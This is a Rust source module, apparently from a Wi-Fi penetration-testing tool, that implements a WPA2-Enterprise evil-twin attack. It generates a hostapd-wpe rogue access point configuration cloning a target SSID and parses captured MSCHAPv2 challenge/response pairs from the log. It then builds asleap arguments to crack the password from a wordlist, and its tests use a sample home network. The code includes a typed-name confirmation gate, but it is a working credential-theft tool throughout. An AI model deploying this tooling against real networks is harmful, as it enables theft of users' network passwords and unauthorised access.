//! The WPA2-Enterprise path: a twin of the target with a rogue RADIUS that
//! answers EAP itself, so the MSCHAPv2 exchange lands in a log, and asleap
//! takes it from there.
//!
//! Off by default. Nothing here is written or started until the screen has
//! been given the target's name typed back to it, and that typed name has to
//! match the locked target exactly.

use std::path::Path;

pub struct Config {
    pub ssid: String,
    pub channel: u16,
    pub iface: String,
    pub hw_mode: char,
}

impl Config {
    pub fn new(ssid: &str, channel: u16, iface: &str) -> Config {
        Config {
            ssid: ssid.to_string(),
            channel,
            iface: iface.to_string(),
            hw_mode: if channel <= 14 { 'g' } else { 'a' },
        }
    }
}

/// Used when the package's own config is not on disk.
pub fn template(c: &Config) -> String {
    format!(
        "# written by shabaka for one test; the target is {ssid} on channel {channel}\n\
interface={iface}\n\
driver=nl80211\n\
ssid={ssid}\n\
hw_mode={hw}\n\
channel={channel}\n\
wpa=2\n\
wpa_key_mgmt=WPA-EAP\n\
wpa_pairwise=CCMP\n\
rsn_pairwise=CCMP\n\
ieee8021x=1\n\
eap_server=1\n\
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user\n\
ca_cert=/etc/hostapd-wpe/certs/ca.pem\n\
server_cert=/etc/hostapd-wpe/certs/server.pem\n\
private_key=/etc/hostapd-wpe/certs/server.key\n\
dh_file=/etc/hostapd-wpe/certs/dh\n",
        ssid = c.ssid,
        channel = c.channel,
        iface = c.iface,
        hw = c.hw_mode
    )
}

/// The package ships a working config with the certificate paths that match
/// its own install; only the four lines that name the target are replaced.
pub fn rewrite(packaged: &str, c: &Config) -> String {
    let mut out = String::new();
    let mut seen_iface = false;
    let mut seen_ssid = false;
    let mut seen_channel = false;
    let mut seen_hw = false;
    for line in packaged.lines() {
        let key = line.split('=').next().unwrap_or("").trim();
        match key {
            "interface" => {
                out.push_str(&format!("interface={}\n", c.iface));
                seen_iface = true;
            }
            "ssid" => {
                out.push_str(&format!("ssid={}\n", c.ssid));
                seen_ssid = true;
            }
            "channel" => {
                out.push_str(&format!("channel={}\n", c.channel));
                seen_channel = true;
            }
            "hw_mode" => {
                out.push_str(&format!("hw_mode={}\n", c.hw_mode));
                seen_hw = true;
            }
            _ => {
                out.push_str(line);
                out.push('\n');
            }
        }
    }
    if !seen_iface {
        out.push_str(&format!("interface={}\n", c.iface));
    }
    if !seen_ssid {
        out.push_str(&format!("ssid={}\n", c.ssid));
    }
    if !seen_channel {
        out.push_str(&format!("channel={}\n", c.channel));
    }
    if !seen_hw {
        out.push_str(&format!("hw_mode={}\n", c.hw_mode));
    }
    out
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Capture {
    pub username: String,
    pub challenge: String,
    pub response: String,
}

impl Capture {
    pub fn summary(&self) -> String {
        format!("{}  challenge {}  response {}", self.username, short(&self.challenge), short(&self.response))
    }
}

fn short(hex: &str) -> String {
    let clean = hex.replace(':', "");
    if clean.len() > 16 {
        format!("{}...", &clean[..16])
    } else {
        clean
    }
}

/// hostapd-wpe prints one block per authentication:
/// `mschapv2: <time>` then indented `username:`, `challenge:`, `response:`.
pub fn parse_captures(log: &str) -> Vec<Capture> {
    let mut out: Vec<Capture> = Vec::new();
    let mut current: Option<Capture> = None;
    for line in log.lines() {
        let trimmed = line.trim();
        if trimmed.to_ascii_lowercase().starts_with("mschapv2:") {
            if let Some(done) = current.take() {
                if !done.username.is_empty() {
                    out.push(done);
                }
            }
            current = Some(Capture::default());
            continue;
        }
        let Some(capture) = current.as_mut() else { continue };
        let lower = trimmed.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix("username:") {
            let _ = rest;
            capture.username = value_of(trimmed).to_string();
        } else if lower.starts_with("challenge:") {
            capture.challenge = value_of(trimmed).to_string();
        } else if lower.starts_with("response:") {
            capture.response = value_of(trimmed).to_string();
        }
    }
    if let Some(done) = current.take() {
        if !done.username.is_empty() {
            out.push(done);
        }
    }
    out
}

fn value_of(line: &str) -> &str {
    line.split_once(':').map(|(_, v)| v.trim()).unwrap_or("")
}

/// asleap takes the challenge and the response as plain hex.
pub fn asleap_args(capture: &Capture, list: &Path) -> Vec<String> {
    vec![
        "-C".to_string(),
        capture.challenge.replace(':', ""),
        "-R".to_string(),
        capture.response.replace(':', ""),
        "-W".to_string(),
        list.display().to_string(),
    ]
}

/// "password:  Ahmed2024"
pub fn parse_asleap(text: &str) -> Option<String> {
    for line in text.lines() {
        let lower = line.to_ascii_lowercase();
        if let Some(at) = lower.find("password:") {
            let value = line[at + "password:".len()..].trim();
            if !value.is_empty() {
                return Some(value.to_string());
            }
        }
    }
    None
}

/// The typed name has to be the target's name. Case and surrounding spaces
/// are forgiven; anything else is a different network.
pub fn confirmation_ok(typed: &str, ssid: &str) -> bool {
    !ssid.trim().is_empty() && typed.trim().eq_ignore_ascii_case(ssid.trim())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_conf_names_the_target_and_keeps_the_rest() {
        let packaged = "# shipped\ninterface=wlan0\nssid=somewhere\nchannel=1\nhw_mode=g\nwpa_key_mgmt=WPA-EAP\n";
        let c = Config::new("Ahmed_Home", 6, "wlan0mon");
        let out = rewrite(packaged, &c);
        assert!(out.contains("interface=wlan0mon"));
        assert!(out.contains("ssid=Ahmed_Home"));
        assert!(out.contains("channel=6"));
        assert!(out.contains("wpa_key_mgmt=WPA-EAP"));
        assert!(out.contains("# shipped"));
    }

    #[test]
    fn the_template_has_the_eap_server_lines_hostapd_wpe_needs() {
        let c = Config::new("Office", 44, "wlan1mon");
        let out = template(&c);
        assert!(out.contains("hw_mode=a"));
        assert!(out.contains("eap_server=1"));
        assert!(out.contains("ieee8021x=1"));
        assert!(out.contains("ssid=Office"));
    }

    #[test]
    fn reads_one_capture_out_of_a_log() {
        let log = "hostapd-wpe: starting\n\
mschapv2: Mon Dec 14 03:20:11 2026\n\
\t username:          ahmed\n\
\t challenge:         3a:4b:5c:6d:7e:8f:90:a1\n\
\t response:          11:22:33:44:55:66:77:88:99:aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88\n\
\t jtr NETNTLM:       ahmed:$NETNTLM$3a4b\n";
        let captures = parse_captures(log);
        assert_eq!(captures.len(), 1);
        assert_eq!(captures[0].username, "ahmed");
        assert_eq!(captures[0].challenge, "3a:4b:5c:6d:7e:8f:90:a1");
        assert!(captures[0].response.starts_with("11:22"));
        assert_eq!(captures[0].summary().contains("ahmed"), true);
    }

    #[test]
    fn two_blocks_are_two_captures_and_an_empty_one_is_dropped() {
        let log = "mschapv2: a\n\t username:          one\n\t challenge:         01\n\t response:         02\n\
mschapv2: b\n\
mschapv2: c\n\t username:          three\n\t challenge:         03\n\t response:         04\n";
        let captures = parse_captures(log);
        assert_eq!(captures.len(), 2);
        assert_eq!(captures[1].username, "three");
    }

    #[test]
    fn asleap_gets_plain_hex_and_the_list() {
        let capture = Capture {
            username: "ahmed".into(),
            challenge: "3a:4b".into(),
            response: "11:22".into(),
        };
        let args = asleap_args(&capture, Path::new("/tmp/list.txt"));
        assert_eq!(args[1], "3a4b");
        assert_eq!(args[3], "1122");
        assert_eq!(args[5], "/tmp/list.txt");
        assert_eq!(parse_asleap("asleap 2.2\npassword:  Ahmed2024\n"), Some("Ahmed2024".to_string()));
    }

    #[test]
    fn the_confirmation_has_to_name_the_target() {
        assert!(confirmation_ok("Ahmed_Home", "Ahmed_Home"));
        assert!(confirmation_ok("  ahmed_home ", "Ahmed_Home"));
        assert!(!confirmation_ok("Ahmed_Home2", "Ahmed_Home"));
        assert!(!confirmation_ok("", "Ahmed_Home"));
        assert!(!confirmation_ok("anything", ""));
    }
}
